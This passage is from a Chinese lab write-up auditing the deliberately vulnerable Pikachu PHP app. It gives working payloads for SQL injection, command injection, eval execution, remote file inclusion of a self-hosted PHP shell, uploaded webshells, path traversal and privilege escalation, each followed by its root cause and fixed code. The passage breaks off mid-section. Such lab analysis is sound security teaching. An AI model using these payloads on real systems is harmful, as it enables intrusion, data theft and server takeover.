11 个用例对应 11 处不同的"拼接现场"。**注意每一行的共同点：变量都在引号里直接展开，没有绑定参数。**

```php
// ① sqli_id.php:27  数字型：$id 没加引号，是"裸"的
$query="select username,email from member where id=$id";

// ② sqli_str.php:28  字符型：单引号包裹
$query="select id,email from member where username='$name'";

// ③ sqli_search.php:30  搜索型：LIKE + 通配符
$query="select username,id,email from member where username like '%$name%'";
//    :34  同一参数第二处消费 —— 直接回显，附加一个 XSS
$html2.="<p class='notice'>用户名中含有{$_GET['name']}的结果如下：<br />";

// ④ sqli_x.php:28  xx 型：多一层括号，闭合方式不同而已
$query="select id,email from member where username=('$name')";

// ⑤ sqli_iu/sqli_reg.php:31  注册处 insert：整条 values 都是拼的
$query="insert into member(username,pw,sex,phonenum,email,address) values(
        '{$getdata['username']}',md5('{$getdata['password']}'),'{$getdata['sex']}',
        '{$getdata['phonenum']}','{$getdata['email']}','{$getdata['add']}')";

// ⑥ 对照组：sqli_iu/sqli_login.php:32-34  同一个文件目录里，登录处做了 escape()
$username=escape($link, $_GET['username']);
$password=escape($link, $_GET['password']);
$query="select * from member where username='$username' and pw=md5('$password')";

// ⑦⑧ 盲注：sqli_blind_b.php:27 / sqli_blind_t.php:28  同一种拼接，只是结果不回显
$query="select id,email from member where username='$name'";

// ⑨ sqli_header/sqli_header.php:35-41  注入点在 HTTP 头里，人眼看不见
//直接获取前端过来的头信息,没人任何处理,留下安全隐患
$remoteipadd=$_SERVER['REMOTE_ADDR'];
$useragent=$_SERVER['HTTP_USER_AGENT'];
$httpaccept=$_SERVER['HTTP_ACCEPT'];
$remoteport=$_SERVER['REMOTE_PORT'];
$query="insert httpinfo(userid,ipaddress,useragent,httpaccept,remoteport)
        values('$is_login_id','$remoteipadd','$useragent','$httpaccept','$remoteport')";

// ⑩ sqli_widebyte.php:28-31  做了 escape()，但连接层字符集是 GBK
$name = escape($link,$_POST['name']);            // 会把 ' 变成 \'
$query="select id,email from member where username='$name'";
$set = "set character_set_client=gbk";           // ← 就是这一行让转义失效

// ⑪ sqli_del.php:38  删除处：is_numeric 原来有，被注释掉了
$query="delete from message where id={$_GET['id']}";
```

#### 复现

统一用 `concat('INJ-',user())` 做标记，命中就说明 SQL 真的被我控制了，而不是页面恰好有这行字。

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| sqli01 | `POST /vul/sqli/sqli_id.php` | `id=1 union select concat('INJ-',user()),database()&submit=查询` | 回显 `INJ-root@localhost`、库名 `pikachu` |
| sqli02 | `GET /vul/sqli/sqli_str.php` | `name=kobe' union select concat('INJ-',user()),database()#&submit=查询` | 回显 `INJ-root@localhost` |
| sqli03 | `GET /vul/sqli/sqli_search.php` | `name=kobe' union select concat('INJ-',user()),2,database()#` | 回显注入结果 + **同参数 XSS 回显**（双侧消费） |
| sqli04 | `GET /vul/sqli/sqli_x.php` | `name=kobe') union select concat('INJ-',user()),database()#` | 回显 `INJ-root@localhost` |
| sqli05 | `POST /vul/sqli/sqli_iu/sqli_reg.php` | `username=INJ88','e10adc...883e','boy','13800000000','inj@pika.com','x')#` | 库里真的多了一条 `INJ88`，**并用它登录成功**（数据落库，不只是报错） |
| sqli06 | `GET /vul/sqli/sqli_iu/sqli_login.php` | `username=vince' #&password=whatever&submit=Login` | **被拦**，回显"登录失败,请重新登录"（`escape()` 把它变成 `vince\' #`）——对照组成立 |
| sqli07 | `GET /vul/sqli/sqli_blind_b.php` | 真：`kobe' and (select length(database()))=7#`；假：`=99#` | 真条件有回显（`length('pikachu')=7`），假条件回显"不存在" |
| sqli08 | `GET /vul/sqli/sqli_blind_t.php` | `kobe' and sleep(3)#` | 响应耗时 **3.95s**（时间盲注生效） |
| sqli09 | `POST sqli_header_login.php`（admin/123456）→ `GET sqli_header.php` 时改 `User-Agent` | `User-Agent: ' or (select sleep(3)) or '1'='1` | 响应 **3.03s**（注入点不在参数里，在头里） |
| sqli10 | `POST /vul/sqli/sqli_widebyte.php`（**原始字节**） | `name=%DF%27 union select concat(0x494E4A2D,user()),database()%23`（`%DF%27` = 字节 `0xDF 0x27`） | 回显 `INJ-`：`0xDF` 把反斜杠吃掉，单引号被"救活" |
| sqli11 | `GET /vul/sqli/sqli_del.php` | `id=1 or 1=1` | `message` 表 **3 条 → 0 条**（整表被删） |

![sqli01 数字型](/images/pikachu-45/sqli01-id.png?v=2)

![sqli02 字符型](/images/pikachu-45/sqli02-str.png?v=2)

![sqli03 搜索型（顺带一个 XSS）](/images/pikachu-45/sqli03-search.png?v=2)

![sqli04 xx 型](/images/pikachu-45/sqli04-x.png?v=2)

![sqli05 注册处 insert 注入](/images/pikachu-45/sqli05-reg.png?v=2)

![sqli06 对照组：登录处已 escape](/images/pikachu-45/sqli06-login-escaped.png?v=2)

![sqli07 布尔盲注（真条件有回显）](/images/pikachu-45/sqli07-blind-b-true.png?v=2)

![sqli07 布尔盲注（假条件无回显）](/images/pikachu-45/sqli07-blind-b.png?v=2)

![sqli08 时间盲注 sleep(3)](/images/pikachu-45/sqli08-blind-t.png?v=2)

![sqli09 HTTP 头注入](/images/pikachu-45/sqli09-header.png?v=2)

![sqli10 宽字节注入](/images/pikachu-45/sqli10-widebyte.png?v=2)

![sqli11 删除注入：3 条变 0 条](/images/pikachu-45/sqli11-del.png?v=2)

#### 成因

**共同根因一句话：把 SQL 语句当字符串拼，等于把数据当代码执行。** 数据库解析器无法区分"我写的 SQL"和"用户的输入"——因为它们在到达解析器之前早就糊成了一串。

但 11 个用例里有 4 个需要单独说，因为它们是**"看起来防了"的典型**：

1. **sqli06 是正面对照，不是漏洞**：`escape()`（即 `mysqli_real_escape_string`）在**字符型**上下文里是有效的——它把 `'` 变成 `\'`，注入的引号永远闭合不了。这说明"转义"这条路在单一字节编码下可行。
2. **sqli10 正好打穿上一条**：一旦数据库连接层用的是 **GBK 等多字节字符集**，`0xDF 0x27` 会被 GBK 解析成**一个合法的汉字**，`0x27`（单引号）就被"吃"进字符里，反斜杠失效。**转义不是安全的充分条件，它依赖编码假设。**
3. **sqli09 说明"参数才是入口"是错的**：User-Agent、Accept、X-Forwarded-For 这些头，用户同样完全可控。只过滤 `$_GET/$_POST` 的 WAF 形同虚设。
4. **sqli11 说明"数字型不用防"是错的**：作者原本写了 `is_numeric()`，后来注释掉就出了洞。数字上下文同样能注入，`1 or 1=1` 就是最好的证明。

#### 修复

**唯一正确答案是参数化查询（预处理绑定），不是转义、不是过滤、不是 WAF。**

```php
// 修复前（sqli_str.php:28）
$query="select id,email from member where username='$name'";
$result=execute($link, $query);
```

```php
// 修复后：预处理 + 绑定参数（数据永远不进 SQL 语法）
$stmt = $link->prepare("select id,email from member where username=?");
$stmt->bind_param('s', $_GET['name']);      // 's' 字符串 / 'i' 整数 / 'd' 浮点
$stmt->execute();
$result = $stmt->get_result();
```

```php
// 修复前（sqli_del.php:38）：数字型也别侥幸
$query="delete from message where id={$_GET['id']}";
```

```php
// 修复后：整数就用强类型 + 白名单式校验，不给拼接任何机会
$id = filter_input(INPUT_GET, 'id', FILTER_VALIDATE_INT);
if ($id === false || $id === null) { exit('非法参数'); }
$stmt = $link->prepare("delete from message where id=?");
$stmt->bind_param('i', $id);
$stmt->execute();
```

```php
// 修复后（sqli_widebyte.php：字符集必须显式钉死为 utf8mb4）
$link->set_charset('utf8mb4');              // 不要用 SET NAMES，也不要留 gbk
$stmt = $link->prepare("select id,email from member where username=?");
$stmt->bind_param('s', $_POST['name']);
```

```php
// 修复后（sqli_header.php：头信息同样要绑定，并做格式校验）
$ua = substr($_SERVER['HTTP_USER_AGENT'] ?? '', 0, 255);   // 先截断，防超长
$stmt = $link->prepare("insert into httpinfo(userid,ipaddress,useragent,httpaccept,remoteport)
                        values(?,?,?,?,?)");
$stmt->bind_param('isssi', $uid, $ip, $ua, $accept, $port);
```

**纵深防御补三条**：① 数据库账号最小权限（业务账号不给 `DROP`/`FILE`）；② 关闭 `display_errors`，别把 SQL 报错回显给攻击者（盲注就靠报错/差异做判断）；③ 统一封装 `db_query($sql, $params)`，让"拼接"在代码审查里一眼可见。

> `sqli03` 还提醒一件事：**同一个参数被消费两次，就要防两次。** 它既拼了 SQL（注入），又直接回显（XSS）。修一个不等于修完。

---

### 3.5 远程命令/代码执行（RCE）· 2 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 从"读数据"直接跳到"控服务器"——最高危的一类 |
| CWE | CWE-78（OS 命令注入）、CWE-95（动态代码执行） |
| 严重度 | 严重 |
| 前置 | 无 |

#### 源码缺陷

```php
// vul/rce/rce_ping.php:26 —— 作者自己在行尾写了注释
$result.=shell_exec('ping '.$ip);//直接将变量拼接进来，没做处理
```

```php
// vul/rce/rce_eval.php:19 —— 把用户输入当 PHP 代码跑
if(@!eval($_POST['txt'])){
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| rce01 | `POST /vul/rce/rce_ping.php` | `ipaddress=127.0.0.1 \| whoami & hostname&submit=submit` | 回显 `Lu`、`LAPTOP-NHG103A6`（命令分隔符 `\|` 生效） |
| rce02 | `POST /vul/rce/rce_eval.php` | `txt=echo "PIKA-EVAL-OK:"; system("whoami");&submit=提交` | 回显 `PIKA-EVAL-OK:Lu`（我写的 PHP 被真的执行了） |

![rce01 命令注入](/images/pikachu-45/rce01-ping.png?v=2)

![rce02 代码执行 eval](/images/pikachu-45/rce02-eval.png?v=2)

#### 成因

- `shell_exec('ping '.$ip)` 把用户输入拼进**命令行字符串**。`;`、`|`、`&`、`&&`、反引号、`$()` 都是 shell 的**控制字符**——它们不是"参数的一部分"，而是"新命令的开始"。我只需要一个 `|`，`whoami` 就成了第二条命令。
- `eval($_POST['txt'])` 更直接：`eval` 的语义就是"把字符串当 PHP 执行"。**只要输入能到 `eval`，就不存在"过滤一下还能用"的方案**——这是设计层面的错误，不是编码疏漏。
- 这两处的共同点：**数据跨过了"语言边界"**（PHP 字符串 → shell 命令行 / PHP 代码）。跨边界的转义规则极其复杂（不同 shell 语法不同），所以工程上的正确答案是**不要跨**。

#### 修复

```php
// 修复前（rce_ping.php:26）
$result.=shell_exec('ping '.$ip);
```

```php
// 修复后：① 先用白名单校验 IP/域名格式；② 用参数数组形式，不经过 shell 解析
$ip = $_POST['ipaddress'] ?? '';
if (!filter_var($ip, FILTER_VALIDATE_IP) && !preg_match('/^[a-z0-9.\-]{1,253}$/i', $ip)) {
    exit('非法目标地址');
}
// escapeshellarg 兜底：整个参数被当成"一个"字符串字面量传给 shell
$out = shell_exec('ping -n 4 ' . escapeshellarg($ip));
// 更稳的做法（不经过 shell）：
// $p = new Process(['ping', '-n', '4', $ip]); $p->run();
```

```php
// 修复前（rce_eval.php:19）
if(@!eval($_POST['txt'])){ ... }
```

```php
// 修复后：直接删掉这个功能。如果业务真的需要"算一个表达式"，用白名单解释器
// 例如只允许数字和四则运算符：
if (!preg_match('/^[0-9+\-*\/(). ]+$/', $code)) { exit('非法表达式'); }
// 或者用专用组件（如 symfony/expression-language）做受限求值，永不 eval 用户输入
```

> eval 这一课要记牢：**`eval` + 用户输入 = 后门**。没有"安全用法"，只有"别这么写"。

---

### 3.6 文件包含 · 2 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 本地包含：读到任意文件（配置、密钥、日志）；远程包含：**直接执行远程 PHP → getshell** |
| CWE | CWE-98（PHP 远程文件包含）、CWE-22（路径穿越） |
| 严重度 | 严重（远程包含=RCE） |
| 前置 | `fi02` 需 `allow_url_include=On`（我已在 php.ini 打开） |

#### 源码缺陷

```php
// vul/fileinclude/fi_local.php:23
include "include/$filename";//变量传进来直接包含,没做任何的安全限制
// :26-28 作者给的"正确写法"注释（白名单），但没启用

// vul/fileinclude/fi_remote.php:37
include "$filename";//变量传进来直接包含,没做任何的安全限制
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| fi01 | `GET /vul/fileinclude/fi_local.php?filename=../../../../Windows/win.ini&submit=提交` | 相对路径穿越 | 页面回显 win.ini 的 `[fonts]`、`for 16-bit app support` 段落 |
| fi02 | `GET /vul/fileinclude/fi_remote.php?filename=http://127.0.0.1:8081/shell.txt&submit=提交` | 指向我自己的服务器 | 回显 `REMOTE-INCLUDE-OK:LAPTOP-NHG103A6`——**远程 PHP 代码被执行了** |

`attacker/shell.txt` 的内容就一行：

```php
<?php echo "REMOTE-INCLUDE-OK:" . php_uname('n') . "|" . __FILE__; ?>
```

![fi01 本地文件包含读到 win.ini](/images/pikachu-45/fi01-local.png?v=2)

![fi02 远程文件包含执行远程代码](/images/pikachu-45/fi02-remote.png?v=2)

#### 成因

- `include "$filename"` 里，变量不是"文件名的一部分"，而是**被 PHP 解释成"要执行哪个文件"**。`../` 让路径穿越出 `include/` 目录；`http://` 让"文件"来自网络——而 `include` 的语义是**解析并执行其中的 PHP 代码**。
- 远程包含之所以比"读文件"严重得多：**读文件只泄露数据，包含会执行。** `shell.txt` 在我的服务器上，我改它的内容，靶场就会执行我改的代码——这就是稳定的后门通道。
- 防御的关键不在"过滤 `../`"（可以被 `....//`、编码、软链接绕过），而在于**不要用用户输入决定 include 什么**。

#### 修复

```php
// 修复前（fi_local.php:23）
include "include/$filename";
```

```php
// 修复后：白名单映射 —— 用户只能从"我准备好的键"里选
$pages = [
    'file1' => __DIR__ . '/include/file1.php',
    'file2' => __DIR__ . '/include/file2.php',
    'file3' => __DIR__ . '/include/file3.php',
];
$key = $_GET['filename'] ?? '';
if (!isset($pages[$key])) { exit('非法文件'); }
include $pages[$key];                 // 永远只包含白名单里的绝对路径
```

```php
// 修复前（fi_remote.php:37）
include "$filename";
```

```php
// 修复后：① 运行时关掉远程包含；② 不允许 URL；③ 仍用白名单
// php.ini: allow_url_include=Off   （生产环境必须 Off）
if (preg_match('#^[a-z]+://#i', $filename)) { exit('不允许远程文件'); }
$real = realpath(__DIR__ . '/include/' . basename($filename));   // basename 掐掉路径
if ($real === false || strpos($real, __DIR__ . '/include/') !== 0) {
    exit('路径越界');                  // 二次确认：解析后的真实路径必须还在允许目录内
}
include $real;
```

> 两个细节值得记住：**`basename()` 掐掉目录部分**，**`realpath()` 再校验前缀**——单用一个都能被绕，两步一起用才稳。

---

### 3.7 不安全的文件下载 · 2 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 任意读取服务器文件：数据库口令、源码、密钥、`C:\Windows\win.ini` 之类 |
| CWE | CWE-22（路径穿越）、CWE-552（外部可访问的文件） |
| 严重度 | 高（配置一泄漏，后面的路全通） |
| 前置 | 无 |

#### 源码缺陷

```php
// vul/unsafedownload/execdownload.php:10-26
$file_path="download/{$_GET['filename']}";      // 用户输入直接拼进路径
$file_path=iconv("utf-8","gb2312",$file_path);   // 只是编码转换，不做任何校验
if(!file_exists($file_path)){ echo "文件不存在"; }
$fp=fopen($file_path,"rb");                      // ← 打开什么文件由攻击者决定
$file_size=filesize($file_path);
Header("Content-Disposition: attachment; filename=".basename($file_path));  // 直接下载
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| dl01 | `GET /vul/unsafedownload/execdownload.php?filename=../../../../../../pika_secret.txt` | 穿越到**站点根之外** | HTTP 200，20 字节，内容 `PIKA-FILEREAD-MARKER`（这是我放在 `C:\` 下、只有本机才有的标记） |
| dl02 | `GET /vul/unsafedownload/execdownload.php?filename=../../../inc/config.inc.php` | 下载到下层配置 | 697 字节，`DBUSER`/`DBPW` 明文（`root`/`root`）——数据库凭据直接泄露 |

![dl01 路径穿越到站点根之外](/images/pikachu-45/dl01-traversal.png?v=2)

![dl02 下载到数据库配置](/images/pikachu-45/dl02-config.png?v=2)

#### 成因

- `"download/{$_GET['filename']}"` 这个拼接里，`../` 是**路径语义**，不是普通字符。`../../../../../../` 每一级都退一层目录，最终跳出 `download/`、跳出站点根，能到 `C:\`。
- `iconv()` 只是字符编码转换，**跟安全毫无关系**——很多代码里出现这种"看起来很严谨"的函数，容易让人误以为做了校验。
- 更隐蔽的一层：`file_exists()` 判断存在性、`filesize()` 判断大小，这些函数都**如实回答了攻击者的问题**——于是这个接口顺带变成了"文件存在性探测"工具（哪个路径返回 200、哪个返回"文件不存在"）。
- 根因：**把用户输入当成"相对路径"用，却没有把它约束在某个目录里。**

#### 修复

```php
// 修复前（execdownload.php:10-26）
$file_path="download/{$_GET['filename']}";
$fp=fopen($file_path,"rb");
```

```php
// 修复后：basename 掐目录 + realpath 定边界 + 白名单扩展名
$base = __DIR__ . '/download/';
$name = basename($_GET['filename'] ?? '');          // 干掉所有 ../ 和目录部分
$path = realpath($base . $name);

if ($path === false || strpos($path, realpath($base) . DIRECTORY_SEPARATOR) !== 0) {
    http_response_code(404); exit('文件不存在');      // 越界和不存在给同样的回应，别当探测器
}
$ext = strtolower(pathinfo($path, PATHINFO_EXTENSION));
if (!in_array($ext, ['jpg', 'png', 'pdf', 'zip'], true)) {
    http_response_code(403); exit('不允许下载该类型');
}
header('Content-Type: application/octet-stream');
header('Content-Disposition: attachment; filename="' . basename($path) . '"');
header('Content-Length: ' . filesize($path));
readfile($path);
```

**再加一层架构级防护**：把可下载文件放到**站点根之外**的目录（如 `D:\files\`），下载接口只做"鉴权 + 转发"。这样即使路径校验被绕过，文件也永远无法被直接 URL 访问。

---

### 3.8 不安全的文件上传 · 3 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 上传 webshell → 直接 RCE；或上传钓鱼页/木马给其他用户下载 |
| CWE | CWE-434（危险类型文件上传）、CWE-646（依赖用户可控的文件名） |
| 严重度 | 严重 |
| 前置 | 无（`up02/up03` 需按其校验方式构造） |

#### 源码缺陷

三个子页面共用 `inc/uploadfunction.php`，正好演示"校验逐层加码，但每层都能被绕过"：

```php
// ① upload_client()：客户端校验，服务端零校验 —— :31 原文件名直接落地
if(!move_uploaded_file($_FILES[$key]['tmp_name'],$save_path.$_FILES[$key]['name'])){
```

```php
// ② upload_sick()：只查 MIME，而 MIME 来自客户端 —— :64-78
if(!in_array($_FILES[$key]['type'], $mime)){        // $_FILES['type'] 是浏览器上报的，可伪造
    ...
}
if(!move_uploaded_file($_FILES[$key]['tmp_name'],$save_path.$_FILES[$key]['name'])){
```

```php
// ③ upload()：后缀 + MIME + getimagesize 三重，但依然能被"图片马"绕过 —— :123-164
if(!in_array(strtolower($arr_filename['extension']),$type)){ ... }   // :123 后缀
if(!in_array($_FILES[$key]['type'], $mime)){ ... }                   // :130 MIME
//通过getimagesize来读取图片的属性，从而判断是不是真实的图片，还是可以被绕过的   ← 作者注释
if(!getimagesize($_FILES[$key]['tmp_name'])){ ... }                  // :136
$new_filename=str_replace('.','',uniqid(mt_rand(100000,999999),true)); // :157 改名（保留原后缀）
```

#### 复现

| # | 请求 | 载荷 / 手法 | 结果 |
|---|---|---|---|
| up01 | `POST /vul/unsafeupload/clientcheck.php`（**跳过浏览器**，用 requests 直接发 multipart） | `uploadfile=shell.php`（内容 `<?php echo "UPLOAD-RCE-OK:" . shell_exec('whoami'); ?>`） | 落地 `uploads/shell.php`，访问回显 **`UPLOAD-RCE-OK:Lu \| LAPTOP-NHG103A6`** |
| up02 | `POST /vul/unsafeupload/servercheck.php` | 用 `DataTransfer` 构造 `File(..., {type:'image/png'})`，文件名仍叫 `s2.php` | 落地 `uploads/s2.php`，回显 `UPLOAD-MIME-BYPASS-OK:Lu`（MIME 是客户端说的） |
| up03 | `POST /vul/unsafeupload/getimagesize.php` → 再 `GET fi_local.php` 包含它 | 真实 JPEG + 尾部追加 `<?php echo 'IMG-SHELL-OK:' . shell_exec('whoami'); ?>`（`img_shell.jpg`，688 字节） | 过 `getimagesize()`，落地 `uploads/2026/11/26/xxx.jpg`；被 `fi_local.php` 包含后回显 `IMG-SHELL-OK`（**getshell**） |

![up01 客户端校验形同虚设](/images/pikachu-45/up01-client.png?v=2)

![up02 伪造 Content-Type 绕过 MIME 校验](/images/pikachu-45/up02-server.png?v=2)

![up03 图片马 + 文件包含 getshell](/images/pikachu-45/up03-getimagesize.png?v=2)

#### 成因

三层防护，三种失效方式，值得逐条记：

| 校验层 | 错在哪 | 我怎么绕的 |
|---|---|---|
| 前端 `onchange="checkFileExt()"` | 校验跑在**攻击者的机器**上。而且它对非法后缀的处理是 `location.reload(true)`，只是"刷新页面" | 根本不打开浏览器，`requests.post` 直接发 multipart；连 JS 都不用看一眼 |
| 服务端 `$_FILES['type']`（MIME） | `type` 是**浏览器上报的字符串**，不是服务器检测出来的 | 构造 `File` 时把 `type` 写成 `image/png`，或者干脆在请求里改 `Content-Type:` 头 |
| `getimagesize()` | 它只检查**文件头是不是合法图片**，不检查"图片里有没有别的代码"；PHP 解析 `.jpg` 里的 `<?php` 只需要文件**能被包含**，不需要它是 `.php` | 用真实图片 + 尾部追加 PHP 代码（图片马），`getimagesize()` 完美通过；再用**文件包含**去执行它 |

三个更深的问题：

1. **原始文件名被直接使用**（`$save_path . $_FILES[$key]['name']`）：攻击者可以传 `../../../shell.php` 往任意目录写；也能传 `.php`、`.phtml`、`.php5` 这类可执行后缀。
2. **上传目录在站点根内且允许执行 PHP**：`uploads/` 就在 `pikachu-master/vul/unsafeupload/` 下，Apache 会老老实实把 `.php` 交给 PHP 解释器。这是 up01/up02 能直接回显的根本原因。
3. **`getimagesize()` 这类"内容检测"永远只是加分项**：它能提高成本，但不能作为唯一防线——因为"能被包含执行"这件事与"它是不是图片"无关。

#### 修复

```php
// 修复前（uploadfunction.php:31）
if(!move_uploaded_file($_FILES[$key]['tmp_name'], $save_path.$_FILES[$key]['name'])){
```

```php
// 修复后：白名单后缀（不看 MIME）→ 随机文件名 → 存到站点根外 → 目录禁执行
$allow = ['jpg', 'jpeg', 'png', 'gif'];
$ext = strtolower(pathinfo($_FILES['uploadfile']['name'], PATHINFO_EXTENSION));

if (!in_array($ext, $allow, true)) { exit('只允许 jpg/png/gif'); }
if ($_FILES['uploadfile']['error'] !== UPLOAD_ERR_OK) { exit('上传失败'); }
if ($_FILES['uploadfile']['size'] > 2 * 1024 * 1024) { exit('文件过大'); }

// 随机文件名 + 强制扩展名（彻底丢掉用户提供的名字）
$name = bin2hex(random_bytes(16)) . '.' . $ext;
$dest = 'D:/files_upload/' . $name;           // 站点根之外，URL 访问不到
if (!move_uploaded_file($_FILES['uploadfile']['tmp_name'], $dest)) { exit('保存失败'); }

// 二次确认真的是图片（作为附加检查，不作为唯一防线）
if (!@getimagesize($dest)) { unlink($dest); exit('不是有效图片'); }
```

**还需要在 Web 服务器层补两刀**（这是最关键的一刀，代码写得再好也不该省）：

```apache
# uploads 目录禁止执行任何脚本（Apache）
<Directory "D:/phpstudy_pro/WWW/pikachu-master/vul/unsafeupload/uploads">
    php_flag engine off
    RemoveHandler .php .phtml .php5 .php7
    <FilesMatch "\.(?i:php|phtml|phar)$">
        Require all denied
    </FilesMatch>
</Directory>
```

> 上传安全的判断标准只有一句：**"这个文件将来会不会被当成代码执行？"** 只要答案可能是"会"，就必须在"目录不许执行 + 站点根之外 + 白名单后缀"这三件事上全都做到。

---

### 3.9 越权（Over Permission）· 2 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 水平越权：看/改**别人的**数据；垂直越权：普通用户干**管理员**的活 |
| CWE | CWE-639（通过用户可控键绕过授权）、CWE-285（授权不当） |
| 严重度 | 高 |
| 前置 | 需登录（水平：任意账号；垂直：level=2 账号） |

#### 源码缺陷

```php
// vul/overpermission/op1/op1_mem.php:22-28  水平越权
if(!check_op1_login($link)){ header("location:op1_login.php"); }   // 只验"登录了没"
$username=escape($link, $_GET['username']);                        // 看谁？用户自己说了算
$query="select * from member where username='$username'";
// 作者在上方注释里自认：这里应该跟登录态关系进行绑定
```

```php
// vul/overpermission/op2/op2_admin_edit.php:22-32  垂直越权
if(!check_op2_login($link)){ header("location:op2_login.php"); }   // 只验"登录了没"，不验"是不是管理员"
$getdata=escape($link, $_POST);//转义
if($insert){
    $query="insert into member(username,pw,...) values(...)";      // 普通用户也能建账号
}
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| op1 | 以 `vince/123456` 登录 → `GET /vul/overpermission/op1/op1_mem.php?username=kobe&submit=submit` | 把 `username` 换成别人的 | 页面回显 kobe 的**手机号、地址、邮箱**——我是 vince，却在看 kobe 的资料 |
| op2 | 以 `pikachu/000000`（**level=2 普通用户**）登录 → `POST /vul/overpermission/op2/op2_admin_edit.php` | `username=hacker34&password=123456&sex=boy&phonenum=13700000000&email=h@evil.com&address=nowhere&submit=submit` | 数据库真的多出 `hacker34 / h@evil.com`——**普通用户成功创建了管理员账号** |

![op1 水平越权：vince 看 kobe 的资料](/images/pikachu-45/op1-horizontal.png?v=2)

![op2 垂直越权：level=2 建出管理员账号](/images/pikachu-45/op2-vertical.png?v=2)

#### 成因

两处的共同病根：**把"认证（Authentication）"当成了"授权（Authorization）"。**

- `check_op1_login()` / `check_op2_login()` 只回答了一个问题："这个请求带没带有效的会话？" 它没有回答第二个问题：**"这个会话有没有权限动这条数据？"**
- **op1 是"数据归属"没绑定**：查询条件 `where username='$username'` 里的 `username` 来自**请求**，而不是来自**会话**。服务端明明知道"我是 vince"（`$_SESSION`），却选择相信"用户说他想看 kobe"。
- **op2 是"角色"没校验**：`op2_admin_edit.php` 是管理接口，但它的门卫只查登录态。`users.level` 这个字段在**登录时**被用来分流页面（1→admin，2→user），可**接口本身**没有复查 level。**前端分流不是授权，接口才是边界。**
- 更根本的：Pikachu 把权限判断散落在每个页面里（`check_op1_login`、`check_op2_login`…），漏一个就是一个洞。授权应该是**统一入口 + 集中策略**。

#### 修复

```php
// 修复前（op1_mem.php:27-28）：身份来自请求
$username=escape($link, $_GET['username']);
$query="select * from member where username='$username'";
```

```php
// 修复后：身份只从会话取；要看别人的资料？先过显式的授权判断
$me = $_SESSION['op1']['username'] ?? null;
if (!$me) { header('Location: op1_login.php'); exit; }

$target = $_GET['username'] ?? $me;
if ($target !== $me && !is_admin($_SESSION['level'])) {   // 非管理员只能看自己
    http_response_code(403); exit('无权查看他人资料');
}
$stmt = $link->prepare("select username,sex,phonenum,email from member where username=?");
$stmt->bind_param('s', $target);
$stmt->execute();
```

```php
// 修复前（op2_admin_edit.php:22）：只验登录
if(!check_op2_login($link)){ header("location:op2_login.php"); }
```

```php
// 修复后：管理接口必须"登录 + 角色 + 操作审计"三件套
require_login();
if (($_SESSION['level'] ?? 0) !== 1) {
    http_response_code(403);
    error_log(sprintf('[越权拦截] user=%s uri=%s ip=%s',
        $_SESSION['username'], $_SERVER['REQUEST_URI'], $_SERVER['REMOTE_ADDR']));
    exit('需要管理员权限');
}
// 关键操作再要求二次确认（如当前口令或 TOTP），并把"谁建了谁"写进审计表
audit_log('create_user', $_SESSION['username'], $_POST['username']);
```

> 一句话记法：**认证回答"你是谁"，授权回答"你能干啥"，两者都要在服务端、在接口里、每一次都问。**

---

### 3.10 目录遍历 · 1 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 通过路径穿越读取/包含任意文件；`require` 场景下等同文件包含 |
| CWE | CWE-22（路径穿越） |
| 严重度 | 中高 |
| 前置 | 无 |

#### 源码缺陷

```php
// vul/dir/dir_list.php:19-22  —— 作者把答案直接写在注释里
$filename=$_GET['title'];
//这里直接把传进来的内容进行了require(),造成问题
require "soup/$filename";
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| dir01 | `GET /vul/dir/dir_list.php?title=../../../../Windows/win.ini` | 目录穿越 | 页面回显 win.ini 内容（`[fonts]`、`for 16-bit app support`）——`require` 把系统文件当 PHP 载入了 |

![dir01 目录遍历 require 读 win.ini](/images/pikachu-45/dir01.png?v=2)

#### 成因

- `require "soup/$filename"` 里的 `../` 是**路径语义**：每退一级就回到上一层目录，直到跳出 `soup/`，最终能落到 `C:\Windows\`。
- 它和 `fi01` 是"同一个洞的两种壳"：`include` 与 `require` 的差别只在"失败时是否致命错误"，**对路径可控这个漏洞毫无区别**。
- 危险还在于 `require` 会**执行**目标文件里的 PHP。如果目标是图片、日志、上传文件，配合"图片马"就能把"读文件"升级成"执行代码"（这正是 `up03` 的最后一跳）。

#### 修复

```php
// 修复前（dir_list.php:22）
require "soup/$filename";
```

```php
// 修复后：白名单键值映射（与 fi_local 同一套思路）
$list = [
    'file1' => __DIR__ . '/soup/file1.php',
    'file2' => __DIR__ . '/soup/file2.php',
    'file3' => __DIR__ . '/soup/file3.php',
];
$key = $_GET['title'] ?? '';
if (!array_key_exists($key, $list)) { exit('非法页面'); }
require $list[$key];
```

> **凡是用用户输入决定"要加载哪个文件"，答案永远只有白名单。** 路径过滤的通用坑：`../` 可以被 `....//`、`%2e%2e%2f`、UTF-8 超长编码、Windows 的 `..\` 与短文件名（`PROGRA~1`）绕过——所以别做黑名单，做白名单。

---
### 3.11 敏感信息泄露 · 1 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 口令哈希、配置、内部路径泄漏 → 为后续爆破/撞库/深入利用提供弹药 |
| CWE | CWE-200（信息暴露）、CWE-522（凭据保护不足） |
| 严重度 | 中（单看危害有限，但是其他攻击的"前置情报"） |
| 前置 | 无 |

#### 源码缺陷

```php
// vul/infoleak/findabc.php:34-35  —— 把口令的 MD5 塞进 Cookie 交给客户端
setcookie('abc[uname]', $_GET['username'], time()+36000);
setcookie('abc[pw]',    md5($_GET['password']), time()+36000);   // 哈希随 Cookie 明文下发
```

另外两个"环境级泄露"（不是代码 bug，是配置问题，但同样要算进这一节）：

```ini
; D:\phpstudy_pro\Extensions\php\php5.6.9nts\php.ini
expose_php = On        ; 响应头暴露 X-Powered-By: PHP/5.6.9
display_errors = On    ; 报错直接回显路径、SQL 语句、函数调用栈
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
